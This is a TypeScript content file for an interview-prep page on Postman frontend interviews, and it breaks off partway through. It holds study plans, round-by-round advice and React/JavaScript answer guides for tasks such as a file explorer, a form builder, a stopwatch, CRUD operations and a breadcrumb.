import type { AuthoredCompanyPreview } from './authored-company-preview.model';

/**
 * Postman frontend interview guide. The reported questions live with the process table (company-interview-processes.ts), and the
 * prompts here are the answer guides of its first row and its locked rows, in the order the rows appear. The guide names no source
 * (`sourceDisplay: 'year'`): rows and rounds show the years their accounts give, and the method note says how the questions were
 * collected. The research record is docs/references/company-questions/postman.md. Open sections (decoders, lens titles, FAQ, free
 * practice, plan focus up to its colon) name a locked row by its topic only and never link its Premium task. Nothing here is a
 * leaked, confirmed or official Postman question. Short quotes come from the careers page of Postman.
 *
 * Each fact is told once. The seven people with the file explorer and their job titles: hero. The largest limits, with the four
 * accounts that we read in full: hero caveat. All other numbers, everything that is not certain, and the subjects that nobody
 * reports: sourceBoundary. The 70 and 30 percent: second decoder. How long the process takes, take-home tasks, full-stack jobs,
 * algorithms, the rule on AI and the open jobs with their date: FAQ. "The wording is ours": trust note, nowhere else. "Which rows
 * render again": first answer guide. The object `start` and the function `rename`: 60-minute plan, and the first answer guide uses them.
 * The two questions of the designer stand in the behavioural list of the process entry, and the first one also in the drill. The short answers to the open rows are in the rows; the third decoder
 * repeats each one in a few words and goes one step further. Tasks, names and data in the guides are made up by us, and the intro above them says so. Labels of facts have
 * no question mark or colon at the end. Code stands between two lines of three backticks; every block was run.
 */
export const POSTMAN_PREVIEW_TITLE = 'Postman Frontend Interview Questions: {#questions} Reported + Guide';
export const POSTMAN_PREVIEW_H1 = 'Postman Frontend Interview Questions';
export const POSTMAN_PREVIEW_DESCRIPTION =
  'Postman frontend interview guide: the file explorer in the machine coding round, a design interview, and {#questions} reported questions.';
export const POSTMAN_PREVIEW_CANONICAL_PATH = '/companies/postman/preview';
export const POSTMAN_PREVIEW_TRUST_NOTE =
  'People who had an interview at Postman reported these questions. The wording is ours, and so are the answer guides. This page has no connection with Postman, and the company has not confirmed anything on it.';

export const POSTMAN_COMPANY_PREVIEW: AuthoredCompanyPreview = {
  slug: 'postman',
  label: 'Postman',
  title: POSTMAN_PREVIEW_TITLE,
  h1: POSTMAN_PREVIEW_H1,
  description: POSTMAN_PREVIEW_DESCRIPTION,
  canonicalPath: POSTMAN_PREVIEW_CANONICAL_PATH,
  trustNote: POSTMAN_PREVIEW_TRUST_NOTE,
  hero: {
    kicker: 'Postman frontend prep guide',
    subtitle:
      'This page is about frontend jobs at Postman, the company, and not about questions on the Postman tool. Expect a small build in React and a system design. One task is reported again and again: a file explorer, with folders inside folders. Seven candidates had it between 2021 and 2025. Three of them had applied as Software Engineer, Senior Engineer or Tech Lead, so prepare it for these jobs too. The newest build that we know of, from May 2026, was a form builder instead (question 2). Tonight, build the file explorer with our plan for 60 minutes, until the folders open and close. This plan is open to everybody.',
    caveat:
      'Only one frontend interview is from 2026, and we could read only four accounts in full. One senior candidate from 2024 gave eight of the {#questions} questions, and for six of them there is no other source. Five more questions, on your work and on the product, are not in this count.',
    chips: ['{#questions} reported questions', '{#reports} public reports, 2018–2026', 'Full practice set requires Premium'],
  },
  studyPriorities: {
    kicker: 'The short plan',
    title: 'Only three days left',
    paragraphs: [
      'Day 1: the file explorer. Build it with the plan for 60 minutes, and once more in the evening from an empty file.',
      'Day 2: the form builder in the morning, because it is the newest build (question 2). In the afternoon, one design with our plan for 45 minutes.',
      'Day 3: the stopwatch, the short answers on the browser, the event loop and React (questions 17 and 19 to 22), and your best project. In the evening, form an opinion on the two questions of the designer.',
    ],
  },
  sourceBoundary: {
    kicker: 'Source boundary · checked December 2026',
    title: 'How much we could read, and what is missing',
    paragraphs: [
      'We used {reports} public accounts, and 17 of them gave us the questions. For 18 of the {#questions} questions, we had only extracts, so details can be missing there. Two of the five accounts of question 19 are for jobs without "frontend" in the title. The senior candidate from 2024 wrote the account about two years later.',
      'Three points are not certain. The page of the San Francisco review also has four questions without a date: the given app (question 4), a team chat and two behavioural ones. We count them for 2024, because they fit the three interviews of this review. One candidate from 2025 was probably in Bengaluru. We count two reviews of January 2025 as one person.',
      'If an account names the place, it is in India, with one exception: San Francisco in 2024. Three accounts name CSS and one names TypeScript, but without a question, so review layout and specificity too. Nobody reports a question on tests or accessibility.',
    ],
  },
  roundSpotlights: [
    {
      id: 'the-file-explorer-build',
      kicker: 'Round decoder',
      title: 'The file explorer: a plan for 60 minutes',
      lede: [
        'Only one candidate gives a time for this build: an hour. Our advice: have a working version by minute 45, and keep the rest for the talk about it.',
      ],
      facts: [
        {
          label: 'Minutes 1 to 7 (ask)',
          value: 'Write three lines at the top of the file: what the user sees, what a click does, and what comes later. Ask the interviewer whether they are right.',
        },
        {
          label: 'Minutes 8 to 12 (the data)',
          value:
            'Type four entries by hand. All of them lie side by side in one object, and a folder names its children in `kids`:\n```\n' +
            'const start = {\n' +
            '  root: {\n' +
            '    id: \'root\', type: \'folder\',\n' +
            '    name: \'Radio\', kids: [\'a\', \'b\'],\n' +
            '  },\n' +
            '  a: {\n' +
            '    id: \'a\', type: \'folder\',\n' +
            '    name: \'Interviews\', kids: [\'c\'],\n' +
            '  },\n' +
            '  b: {\n' +
            '    id: \'b\', type: \'folder\',\n' +
            '    name: \'Music\', kids: [],\n' +
            '  },\n' +
            '  c: {\n' +
            '    id: \'c\', type: \'file\',\n' +
            '    name: \'River.mp3\',\n' +
            '  },\n' +
            '};\n```\nSay why: a rename changes one entry, no matter how deep it lies.',
        },
        {
          label: 'If the data arrives nested',
          value:
            'Turn it into such an object once, when it arrives:\n```\n' +
            'function flat(node, items = {}) {\n' +
            '  const { children, ...entry } = node;\n' +
            '  items[node.id] = {\n' +
            '    type: children ? \'folder\' : \'file\',\n' +
            '    ...entry,\n' +
            '    kids: children?.map((kid) => kid.id),\n' +
            '  };\n' +
            '  for (const kid of children ?? []) {\n' +
            '    flat(kid, items);\n' +
            '  }\n' +
            '  return items;\n' +
            '}\n```\nKeep the id of the top folder beside it, because it is not always `root`. If the data has only names, first give each entry a new id, for example with `crypto.randomUUID()`. A path such as `Radio/Interviews` is no good id, because names repeat and change.',
        },
        {
          label: 'Minutes 13 to 28 (rows)',
          value:
            'First render all entries, without a click. Then add the button and `hidden`, and run the code again:\n```\n' +
            'function Entry({ id, items }) {\n' +
            '  const [open, setOpen] =\n' +
            '    useState(false);\n' +
            '  const { name, kids } = items[id];\n' +
            '  if (!kids) return <li>{name}</li>;\n' +
            '  return (\n' +
            '    <li>\n' +
            '      <button\n' +
            '        aria-expanded={open}\n' +
            '        onClick={() => setOpen(!open)}\n' +
            '      >\n' +
            '        {name}\n' +
            '      </button>\n' +
            '      <ul hidden={!open}>\n' +
            '        {kids.map((kid) => (\n' +
            '          <Entry\n' +
            '            key={kid}\n' +
            '            id={kid}\n' +
            '            items={items}\n' +
            '          />\n' +
            '        ))}\n' +
            '      </ul>\n' +
            '    </li>\n' +
            '  );\n' +
            '}\n```\nPut `start` into `useState`, and render `<ul><Entry id="root" items={items} /></ul>`. If your CSS sets `display` on the list, `hidden` stops working, so add `[hidden] { display: none !important; }`. This version renders closed folders too, so it is slow for a very large tree. And each folder keeps its own `open`, so a moved folder closes. The answer guide of question 1 renders only the open rows, and keeps all open ids in one `Set`.',
        },
        {
          label: 'Minutes 29 to 40 (one change)',
          value:
            'Rename a folder. Before you type, say how many entries change: only one.\n```\n' +
            'const rename = (items, id, name) => ({\n' +
            '  ...items,\n' +
            '  [id]: { ...items[id], name },\n' +
            '});\n```\nA new folder would change two entries: its own, and the `kids` of its parent.',
        },
        {
          label: 'Minutes 41 to 45 (try to break it)',
          value: 'Take an empty folder, two folders with the same name, and a very long name. Then put the mouse away and use only the keyboard.',
        },
        {
          label: 'Minutes 46 to 60 (talk)',
          value: 'Say what you left out and what you would build next, such as the roles of a tree and its arrow keys.',
        },
      ],
      practiceLink: { label: 'Practise: turn a flat list into a tree (free)', path: '/javascript/coding/js-build-tree-from-flat-list' },
      processLink: { label: 'See the machine coding interview in the reported process', fragment: 'postman-interview-process-1-stage-machine-coding' },
    },
    {
      id: 'the-design-round-with-ai',
      kicker: 'Round decoder',
      title: 'The design interview: mostly about the frontend',
      lede: [
        'In May 2026, the interviewer expected about 70 percent of the talk on the frontend and 30 percent on the backend. No account says how long this interview is. Our plan below is for 45 minutes.',
      ],
      facts: [
        {
          label: 'Before you begin',
          value: 'Ask: "May I use a search engine or AI here? Would you like to see that window too?"',
        },
        {
          label: 'Minutes 1 to 8 (the screens, without AI)',
          value: 'Agree on the screens, on who uses them, and on what you leave out. Draw them, and give each part a name.',
        },
        {
          label: 'Minutes 9 to 22 (the data)',
          value: 'What does the browser keep, and what does it request? Then say what the user sees while a request runs, and when it fails.',
        },
        {
          label: 'Minutes 23 to 35 (one hard part)',
          value: 'Go into depth once, for example with a list that grows, or with two people who edit the same text. Speak about the backend here too: what does the server send, and in which order?',
        },
        {
          label: 'Minutes 36 to 40 (easy to forget)',
          value: 'Loading: which code comes first, and which can wait? Accessibility: does it work with the keyboard only? Security: which text comes from other users, and what may it contain?',
        },
        {
          label: 'Minutes 41 to 45 (the end)',
          value: 'Name two trade-offs, and what you would measure after the first week.',
        },
        {
          label: 'A good prompt',
          value: '"Here is my plan for loading the next part of a list. Name five ways in which it can fail." You decide which of the five matters, and why.',
        },
      ],
      practiceLink: { label: 'Practise: a method for frontend system design (free guide)', path: '/guides/system-design-blueprint' },
      processLink: { label: 'See the system design interview in the process', fragment: 'postman-interview-process-1-stage-system-design' },
    },
    {
      id: 'follow-up-questions',
      kicker: 'Round decoder',
      title: 'JavaScript and React: five follow-up questions',
      lede: ['These five can come next, although no account names them. "You said" repeats the short answer to the reported question.'],
      facts: [
        {
          label: 'From the address to the page (question 17)',
          value:
            'You said: address, server, HTML and CSS, layout, pixels. Now: does every script stop the page? A plain script stops the parser while it loads and runs. With `defer`, it waits until the whole HTML has been read, and the order is kept. With `async`, it loads beside the parser, but it stops the parser while it runs, and two of them can run in either order.',
        },
        {
          label: 'The event loop (question 19)',
          value:
            'You said: the current code, then all microtasks, then the next task. Now: what does this print?\n```\n' +
            'async function lunch() {\n' +
            "  console.log('soup');\n" +
            '  await null;\n' +
            "  console.log('bread');\n" +
            '}\n' +
            "setTimeout(() => console.log('coffee'));\n" +
            'lunch();\n' +
            "console.log('water');\n```\nIt prints soup, water, bread, coffee. The first part of `lunch` runs at once. The rest is a microtask, so it comes after the current code and before the timer.",
        },
        {
          label: 'PureComponent and memo (question 21)',
          value:
            'You said: both compare the props one level deep. Now: when does `memo` not help? When the parent builds a new object or function in each render, as in `<Price style={{ top: 4 }} />`. The two objects look alike, but they are not the same one, so `Price` renders each time. Move the object out of the component, or keep it with `useMemo`.',
        },
        {
          label: 'Function and class, an old callback (question 22)',
          value:
            'You said: a class reads its props late, and a function keeps those of its render. Now: where can a user see this? You press Reserve for the film at 18:00, and you open the film at 21:00 while the request is on its way. The class reads `this.props` late and says "21:00 is reserved". The function still has the props of its render and says "18:00 is reserved".',
        },
        {
          label: 'Function and class, errors (question 22)',
          value:
            'What can only a class do? It can catch an error of the components inside it, with `getDerivedStateFromError` and `componentDidCatch`. This is an error boundary, and React has no hook for it. It does not catch an error in a click handler, in a timer or after a normal `await`.',
        },
      ],
      practiceLink: { label: 'Practise: why a callback sees an old state (free)', path: '/react/trivia/react-stale-state-closures' },
      processLink: { label: 'See the technical knowledge interview in the process', fragment: 'postman-interview-process-2-stage-technical-knowledge' },
    },
    {
      id: 'the-talk-with-the-designer',
      kicker: 'Round decoder',
      title: 'The last talk: a designer asks what you would build',
      lede: [
        'The candidate from May 2026 finished with a principal designer. The designer wanted to know how an engineer works together with designers. Both reported questions ask for an opinion, so form yours before the call.',
      ],
      facts: [
        {
          label: 'Half an hour before the call',
          value:
            'Use Postman yourself: make a collection with one folder and three requests. Write down each moment in which you waited, searched, or were not sure. One of these moments is your feature.',
        },
        {
          label: 'Your feature in four sentences',
          value: 'Who has the problem, and when? What is the smallest version that helps? What does the user see when it fails? How would you know after a month that it was worth it?',
        },
        {
          label: 'An app that you like',
          value: 'For example: "In my train app, the platform stands above the time. I open it on the stairs, and there I need the platform first." Name the moment and the decision, not the colours.',
        },
        {
          label: 'The five values',
          value:
            'Postman lists them on its careers page: Create with curiosity, Earn trust, Embrace constraints, Win together, Own & deliver. "Embrace constraints" fits a feature with a small first version. "Win together" fits a story about you and a designer.',
        },
      ],
      drill: {
        note: 'The first one was asked in May 2026. The other two are ours, and they fit the same talk.',
        questions: [
          { id: 'next-feature', text: 'You work on the frontend of Postman now. Which feature do you want to build, and why?', source: 'Frontend, May 2026', kind: 'view' },
          { id: 'too-slow-to-build', text: 'A designer shows you a screen that would take three weeks to build. How do you answer?', source: 'Our question', kind: 'approach' },
          { id: 'disagreed-with-a-designer', text: 'Tell us about a time when you and a designer wanted different things.', source: 'Our question' },
        ],
        checks: ['The story takes two minutes or less.', 'I say what I did, and what the designer added.'],
        viewChecks: ['I can say it in one minute.', 'I name a person who has the problem, not only the idea.'],
      },
      practiceLink: { label: 'How to tell a story about your work (free guide)', path: '/guides/behavioral/stories' },
      processLink: { label: 'See this talk in the reported process', fragment: 'postman-interview-process-1-stage-product-and-culture-talk' },
    },
  ],
  roleLenses: {
    kicker: 'Role lenses',
    title: 'What to prepare for your job',
    intro: 'Take the group that is closest to your job.',
    items: [
      {
        title: 'Frontend jobs in Bengaluru and other places in India',
        description:
          'Take the build first and the design second. Four accounts from 2025 and 2026 belong here. All four have a build, and three have a system design as well.',
        practiceFocus: 'Days 1 to 4 of the plan, then day 7.',
      },
      {
        title: 'Frontend jobs in San Francisco',
        description:
          'The one candidate, from October 2024, first talked with a recruiter and a hiring manager. Then came three interviews: system design, frontend UI and product sense.',
        practiceFocus: 'The given app and the team chat (questions 4 and 8), then the behavioural questions on the business and on a feature that disappoints.',
      },
      {
        title: 'Senior engineer or tech lead',
        description:
          'You still build. In 2025, two senior candidates had the file explorer, and in 2022 a tech lead had it too. Questions about large code bases can come on top.',
        practiceFocus: 'Days 1 and 4, then the two questions on a monorepo (9 and 10) aloud.',
      },
    ],
  },
  prompts: {
    kicker: 'Answer guides',
    title: 'Answer guides for the reported questions',
    intro:
      'The first question and each locked one has a guide: a task, questions for the interviewer, the steps of a good answer, and one case that breaks a common solution. We made up all tasks, names and data in them.',
    itemListName: 'Postman frontend interview answer guides',
    items: [
      {
        id: 'a-flat-map-of-folders',
        title: 'Folders in folders: keep the data flat',
        statement:
          'Our example: a radio station keeps its recordings in folders. Show them in React, so that each folder opens and closes. Then comes the second request: rename a folder, and move one folder into another.',
        whatThisMeasures: 'The shape of your data: do you choose it before the first component, and does it still fit when the second request comes?',
        clarifyFirst: [
          'Does each folder have an id, or only a name?',
          'Do I get all the data at once, or one folder at a time?',
          'If I close a folder and open it again, should the folders inside it still be open?',
        ],
        strongAnswer: [
          'Keep all entries in one flat object. One of them is `{ id: \'a\', type: \'folder\', name: \'Interviews\', kids: [\'c\'] }`, and `kids` holds the ids of the children. The plan for 60 minutes shows the whole object, `start`.',
          'The plan also has the function `rename`. It copies one entry and the object around it. With nested data, you would have to copy each folder on the way down.',
          'Keep the ids of the open folders in a `Set` of its own, because they belong to the screen. The rows and their depth follow from these two. `top` is the id of the top folder, here `root`:\n```\n' +
            'function visibleRows(items, open, top) {\n' +
            '  const rows = [];\n' +
            '  const walk = (id, depth) => {\n' +
            '    rows.push({ id, depth });\n' +
            '    if (!open.has(id)) return;\n' +
            '    const kids = items[id].kids ?? [];\n' +
            '    for (const kid of kids) {\n' +
            '      walk(kid, depth + 1);\n' +
            '    }\n' +
            '  };\n' +
            '  walk(top, 0);\n' +
            '  return rows;\n' +
            '}\n```',
          'Write one component for a row. With `memo`, React skips a row when its four props have not changed. Keep it with the React Compiler too, because the compiler does not skip single rows in a `map`.\n```\n' +
            'const Row = memo(\n' +
            '  ({ item, depth, isOpen, toggle }) => (\n' +
            '    <li\n' +
            '      style={{ paddingLeft: depth * 16 }}\n' +
            '    >\n' +
            '      {item.type === \'folder\' ? (\n' +
            '        <button\n' +
            '          aria-expanded={isOpen}\n' +
            '          onClick={() => toggle(item.id)}\n' +
            '        >\n' +
            '          {item.name}\n' +
            '        </button>\n' +
            '      ) : (\n' +
            '        item.name\n' +
            '      )}\n' +
            '    </li>\n' +
            '  ),\n' +
            ');\n```',
          'This component joins the parts. A click makes a new `Set`, because React does not see a change inside the old one. `delete` returns false when the id was not in it:\n```\n' +
            'function Explorer({ top }) {\n' +
            '  const [items, setItems] =\n' +
            '    useState(start);\n' +
            '  const [open, setOpen] = useState(\n' +
            '    new Set([top]),\n' +
            '  );\n' +
            '  const rows = visibleRows(\n' +
            '    items, open, top,\n' +
            '  );\n' +
            '\n' +
            '  const toggle = useCallback((id) => {\n' +
            '    setOpen((old) => {\n' +
            '      const next = new Set(old);\n' +
            '      if (!next.delete(id)) next.add(id);\n' +
            '      return next;\n' +
            '    });\n' +
            '  }, []);\n' +
            '\n' +
            '  return (\n' +
            '    <ul>\n' +
            '      {rows.map((row) => (\n' +
            '        <Row\n' +
            '          key={row.id}\n' +
            '          item={items[row.id]}\n' +
            '          depth={row.depth}\n' +
            '          isOpen={open.has(row.id)}\n' +
            '          toggle={toggle}\n' +
            '        />\n' +
            '      ))}\n' +
            '    </ul>\n' +
            '  );\n' +
            '}\n```\n`useCallback` keeps `toggle` the same. Otherwise, `memo` sees a new prop in each row. For the rename, add a button that calls `setItems((all) => rename(all, \'a\', \'Talks\'))`. Then say aloud: "Only the entry of Interviews is new. React renders this one row again and skips the rows inside it."',
          'For a very large tree, the API sends one level at a time. This is why each entry has a `type`: a folder without `kids` is not loaded yet. When somebody opens it, show "loading" in its row and fetch its children. Then store the children and `kids` in one step. If you set `kids` first, the page breaks, because a row gets no `item`.',
          'To move a folder, first check that the target is not inside it:\n```\n' +
            'const holds = (items, id, target) =>\n' +
            '  id === target ||\n' +
            '  (items[id].kids ?? []).some((kid) =>\n' +
            '    holds(items, kid, target),\n' +
            '  );\n```\nThen find the old parent with `Object.values(items).find((e) => e.kids?.includes(id))`. First take the id out there. Then add it to the new parent in the new object. If you write both changes into one object, a move into the same folder shows the row twice. The target must be loaded, or it has no `kids` yet.',
          'The buttons work with the keyboard at once, but a screen reader does not hear the depth. A real tree needs `role="tree"` on the `ul`, and `role="treeitem"` and `aria-level` on each `li`. The `li` then takes the focus and `aria-expanded` in place of the button, and arrow keys move from row to row. Name this as your next step.',
        ],
        commonMiss:
          'Moving Interviews into a folder that lies inside Interviews. No line throws an error. But the top folder does not lead to either of them any more, so both disappear from the page.',
        resourceLabel: 'Why a component renders although its props are the same (free)',
        resourcePath: '/react/trivia/react-rerender-decision-and-render',
      },
      {
        id: 'fields-and-answers',
        title: 'A form builder in React',
        statement:
          'A running club makes the sign-up form for its race. The organiser adds fields, each with a label and a type: a choice (the size of the shirt), yes/no, or one line of text. Some fields change later, when the first runners have already filled in the form.',
        whatThisMeasures: 'Do you keep the description of a field apart from the answer that somebody gives in it?',
        clarifyFirst: [
          'What happens to an answer when the type of its field changes?',
          'Must some of the fields have an answer?',
          'Can the organiser change the order of the fields?',
        ],
        strongAnswer: [
          'Keep two values in state. `fields` is a list with entries like `{ id, type: \'choice\', label: \'Shirt\', options: [{ id: \'o1\', label: \'S\' }] }`. `answers` is an object with one answer for each id. The editor and the form both render from `fields`, so they cannot differ.',
          'A new field comes together with its empty answer. For yes/no, this is `null`: nobody has chosen yet.\n```\n' +
            'const empty = {\n' +
            '  choice: \'\', yesno: null, line: \'\',\n' +
            '};\n' +
            '\n' +
            'function addField(type) {\n' +
            '  const id = crypto.randomUUID();\n' +
            '  const field = {\n' +
            '    id, type, label: \'\', options: [],\n' +
            '  };\n' +
            '  setFields((all) => [...all, field]);\n' +
            '  setAnswers((all) => ({\n' +
            '    ...all, [id]: empty[type],\n' +
            '  }));\n' +
            '}\n```\nDo not use the label as the key, because two fields can both be called "Name".',
          'When the type of a field changes, its old answer goes too: `setAnswers((all) => ({ ...all, [id]: empty[type] }))`. Do the same when an option goes away and the answer holds it. Otherwise, the page and the state differ, and nobody notices. A `<select>` also needs an empty first option, such as "Please choose". Without it, the page shows the next option, although the answer is empty. An answer is the id of an option, so a new label does no harm.',
          'One object says which component belongs to which type: `{ choice: ChoiceField, yesno: YesNoField, line: LineField }`. A new type is then one more entry here, and one in `empty`. Take two radio buttons for yes/no, because a checkbox without a tick can mean "no" or "not seen yet":\n```\n' +
            'function YesNoField(props) {\n' +
            '  const { field, value, onAnswer } = props;\n' +
            '  const button = (answer, text) => (\n' +
            '    <label>\n' +
            '      <input\n' +
            '        type="radio"\n' +
            '        name={field.id}\n' +
            '        checked={value === answer}\n' +
            '        onChange={() =>\n' +
            '          onAnswer(field.id, answer)\n' +
            '        }\n' +
            '      />\n' +
            '      {text}\n' +
            '    </label>\n' +
            '  );\n' +
            '  return (\n' +
            '    <fieldset>\n' +
            '      <legend>{field.label}</legend>\n' +
            '      {button(true, \'Yes\')}\n' +
            '      {button(false, \'No\')}\n' +
            '    </fieldset>\n' +
            '  );\n' +
            '}\n```\nWith `null`, neither of the two is on.',
          'One function returns the fields that still need an answer:\n```\n' +
            'const missing = (fields, answers) =>\n' +
            '  fields.filter((f) => {\n' +
            '    const answer = answers[f.id] ?? \'\';\n' +
            '    return String(answer).trim() === \'\';\n' +
            '  });\n```\nIt finds `null` and a few spaces. A "no" counts as an answer, because its text is "false". If only a "yes" is allowed, as in "I accept the rules", the field needs one more rule.',
          'Some runners have already sent the form. Store each sent form with the version of the fields that this runner saw. A later change then touches only the forms that are still open.',
        ],
        commonMiss:
          'Changing the type and keeping the answer. A runner has typed "Kim", and the organiser turns this field into yes/no. Neither button is on, but `missing` still finds a text. The form goes out with "Kim" as the answer to a yes/no question.',
        resourceLabel: 'Controlled and uncontrolled inputs (free)',
        resourcePath: '/react/trivia/react-controlled-vs-uncontrolled',
      },
      {
        id: 'three-buttons-one-reducer',
        title: 'A stopwatch in React',
        statement:
          'A dance school measures how long a rehearsal takes. The page shows minutes, seconds and tenths, and it has the buttons Start, Pause and Reset.',
        whatThisMeasures: 'Does the clock stay right when somebody clicks the buttons in an order you did not expect?',
        clarifyFirst: [
          'What should Reset do while the time is running?',
          'After a pause, does Start go on from the old time?',
          'How exact must the time on the page be?',
        ],
        strongAnswer: [
          'Do not count ticks, because a browser slows down the timers of a hidden tab. Store when the clock was started, and work out the difference.',
          'Put the rules into a reducer, a function that takes the old state and an action and returns the new state:\n```\n' +
            'function reducer(state, { type, at }) {\n' +
            '  const { saved, startedAt } = state;\n' +
            '  const running = startedAt !== null;\n' +
            '  if (type === \'start\' && !running) {\n' +
            '    return { saved, startedAt: at, now: at };\n' +
            '  }\n' +
            '  if (type === \'pause\' && running) {\n' +
            '    const total = saved + at - startedAt;\n' +
            '    return { saved: total, startedAt: null };\n' +
            '  }\n' +
            '  if (type === \'tick\' && running) {\n' +
            '    return { ...state, now: at };\n' +
            '  }\n' +
            '  if (type === \'reset\') {\n' +
            '    return { saved: 0, startedAt: null };\n' +
            '  }\n' +
            '  return state;\n' +
            '}\n```',
          'The time on the page is `saved`. While the clock runs, add `now - startedAt`.',
          'Each action brings the time with it: `dispatch({ type: \'start\', at: performance.now() })`. A reducer must be pure: the same input gives the same result, so it may not read the clock.',
          '`performance.now()` begins again after a reload, and in some browsers it stands still while the laptop sleeps. If the time must survive this, take `Date.now()`. Its drawback: it jumps when somebody changes the clock of the device.',
          'The interval belongs in an effect that depends on `running`:\n```\n' +
            'const running = state.startedAt !== null;\n' +
            '\n' +
            'useEffect(() => {\n' +
            '  if (!running) return;\n' +
            '  const id = setInterval(() => {\n' +
            '    const at = performance.now();\n' +
            '    dispatch({ type: \'tick\', at });\n' +
            '  }, 100);\n' +
            '  return () => clearInterval(id);\n' +
            '}, [running]);\n```\nReact runs the cleanup after Pause, after Reset, and when the component leaves the page.',
          'Cut the tenths off with `Math.floor(time / 100)`, and do not round. After 59.96 seconds, `toFixed(1)` gives 60.0, and the page would show 0:60.0.',
        ],
        commonMiss:
          'Starting the interval in the click handler, with its id in a ref. A double click on Start begins two intervals. The ref knows only the second one, so Pause cannot stop the first.',
        resourceLabel: 'What belongs in a ref, and what in state (free)',
        resourcePath: '/react/trivia/react-useref-vs-usestate',
      },
      {
        id: 'one-action-at-a-time',
        title: 'Create, edit and delete in a given app',
        statement:
          'Neighbours lend each other tools. The app that you get shows a list of tools and a form for the selected one, but it cannot save anything. Add create, edit and delete.',
        whatThisMeasures: 'Do you find your way in code that somebody else wrote, and do you finish one action before you begin the next?',
        clarifyFirst: [
          'May I change the server too, or only the page?',
          'Does the server send the saved entry back?',
          'Should a user be able to undo a delete?',
        ],
        strongAnswer: [
          'Run the app first, click a tool, and find out where the data is. In our app, `tools` holds the list, and `selectedId` says which tool is in the form. Edit changes only `tools`. The other two can change both.',
          'Write create, and finish it before you begin with edit. `fetch` does not throw an error for a 404 or a 500, so test `response.ok`:\n```\n' +
            'async function create(draft) {\n' +
            '  const response = await fetch(\'/api/tools\', {\n' +
            '    method: \'POST\',\n' +
            '    headers: {\n' +
            '      \'Content-Type\': \'application/json\',\n' +
            '    },\n' +
            '    body: JSON.stringify(draft),\n' +
            '  });\n' +
            '  if (!response.ok) {\n' +
            '    throw new Error(\'Not saved\');\n' +
            '  }\n' +
            '  const tool = await response.json();\n' +
            '  setTools((all) => [...all, tool]);\n' +
            '  setSelectedId(tool.id);\n' +
            '}\n```\nTake the tool from the response, because the server has given it an id.',
          'Edit is almost the same, with `PUT` and the id in the address. In the list, one entry changes: `all.map((t) => (t.id === tool.id ? tool : t))`.',
          'Switch Save and Delete off while a request is on its way. Otherwise, a double click creates the tool twice. If `create` throws an error, keep the text in the form and show the error next to the button.',
          'Let a delete wait for the server too. If it fails, the row, the selection and the text in the form stay as they are:\n```\n' +
            'async function remove(tool) {\n' +
            '  const response = await fetch(\n' +
            '    `/api/tools/${tool.id}`,\n' +
            '    { method: \'DELETE\' },\n' +
            '  );\n' +
            '  if (!response.ok) {\n' +
            '    throw new Error(\'Not deleted\');\n' +
            '  }\n' +
            '  const place = tools.indexOf(tool);\n' +
            '  const next =\n' +
            '    tools[place + 1] ?? tools[place - 1];\n' +
            '  setTools((all) =>\n' +
            '    all.filter((t) => t.id !== tool.id),\n' +
            '  );\n' +
            '  setSelectedId((now) =>\n' +
            '    now === tool.id ? next?.id : now,\n' +
            '  );\n' +
            '}\n```\nIf this tool is still in the form, the form now shows the next one. If you take the row away before the response, the page feels quicker. But after an error, you must bring back the row, its place and the selection.',
          'After the last delete, no tool is left, so show no form. Otherwise, give the form the id of its tool as `key`:\n```\n' +
            '{tool && (\n' +
            '  <ToolForm\n' +
            '    key={tool.id}\n' +
            '    tool={tool}\n' +
            '    onSave={save}\n' +
            '  />\n' +
            ')}\n```\nFor another tool, React then builds a new form, and its fields start with the right values. The drawback: text that is not saved yet is gone, so ask the user first.',
          'At the end, stop the server and click each button once. The page should say what went wrong.',
        ],
        commonMiss:
          'The same form without `key`. `useState(tool.name)` reads the name only once, so after a click on the drill, the form still shows "Ladder". If you save now, the drill gets the name of the ladder.',
        resourceLabel: 'When state is a copy of a prop (free)',
        resourcePath: '/react/trivia/react-derived-state-anti-pattern',
      },
      {
        id: 'walk-up-to-the-first-page',
        title: 'A breadcrumb: begin at the page and walk up',
        statement:
          'A garden centre sells an apple tree. Above it, the page shows the path: Plants, Trees, Fruit trees, Apple tree. In the data, each entry has an id, a name and the id of its parent.',
        whatThisMeasures: 'Do you choose the object first, and do you ask about the cases that it leaves open?',
        clarifyFirst: [
          'Can an entry have two parents?',
          'What should a phone show when the path is too long?',
          'Is the last step a link or only text?',
        ],
        strongAnswer: [
          'Begin at the page and walk up. `unshift` puts each parent in front of the others:\n```\n' +
            'function trail(byId, id) {\n' +
            '  const path = [];\n' +
            '  const seen = new Set();\n' +
            '  let entry = byId[id];\n' +
            '  while (entry && !seen.has(entry.id)) {\n' +
            '    seen.add(entry.id);\n' +
            '    path.unshift(entry);\n' +
            '    entry = byId[entry.parent];\n' +
            '  }\n' +
            '  return path;\n' +
            '}\n```',
          'The Set `seen` is for a mistake in the data. If two entries name each other as parent, the loop would never end, and the tab would freeze.',
          'Render a `nav` with `aria-label="Breadcrumb"` and an ordered list in it. The last step is the page itself, so it is text with `aria-current="page"`.',
          'Hide each separator, such as an arrow, with `aria-hidden="true"`. Otherwise, a screen reader reads all of them aloud.',
          'On a phone, show the first step, the last two, and a button "Show all steps" for the others.',
          'The tree table can use the same entries. Add a field for each other column, such as the number in stock. `open` is a `Set` with the ids of the open rows:\n```\n' +
            'const plants = [\n' +
            '  { id: 1, name: \'Plants\', parent: null },\n' +
            '  { id: 2, name: \'Trees\', parent: 1 },\n' +
            '  { id: 3, name: \'Apple tree\', parent: 2 },\n' +
            '];\n' +
            '\n' +
            'function tableRows(list, open) {\n' +
            '  const rows = [];\n' +
            '  const kidsOf = (id) =>\n' +
            '    list.filter((e) => e.parent === id);\n' +
            '  const walk = (id, depth) => {\n' +
            '    for (const entry of kidsOf(id)) {\n' +
            '      const hasKids =\n' +
            '        kidsOf(entry.id).length > 0;\n' +
            '      rows.push({\n' +
            '        ...entry, depth, hasKids,\n' +
            '      });\n' +
            '      if (open.has(entry.id)) {\n' +
            '        walk(entry.id, depth + 1);\n' +
            '      }\n' +
            '    }\n' +
            '  };\n' +
            '  walk(null, 0);\n' +
            '  return rows;\n' +
            '}\n```',
          'Render each of these rows as a `tr` in a normal table. The first cell holds the name, and `depth` moves it to the right. With `hasKids`, the name is a `button` with `aria-expanded`, and a click changes `open`. `role="treegrid"` with `aria-level` is the next step, because it also needs arrow keys.',
        ],
        commonMiss:
          'Trusting one `parent` when an entry belongs to two places. The shop also has the apple tree under Gifts, but a visitor who came from there reads "Plants, Trees". Put the path into the URL, and use it when it is there.',
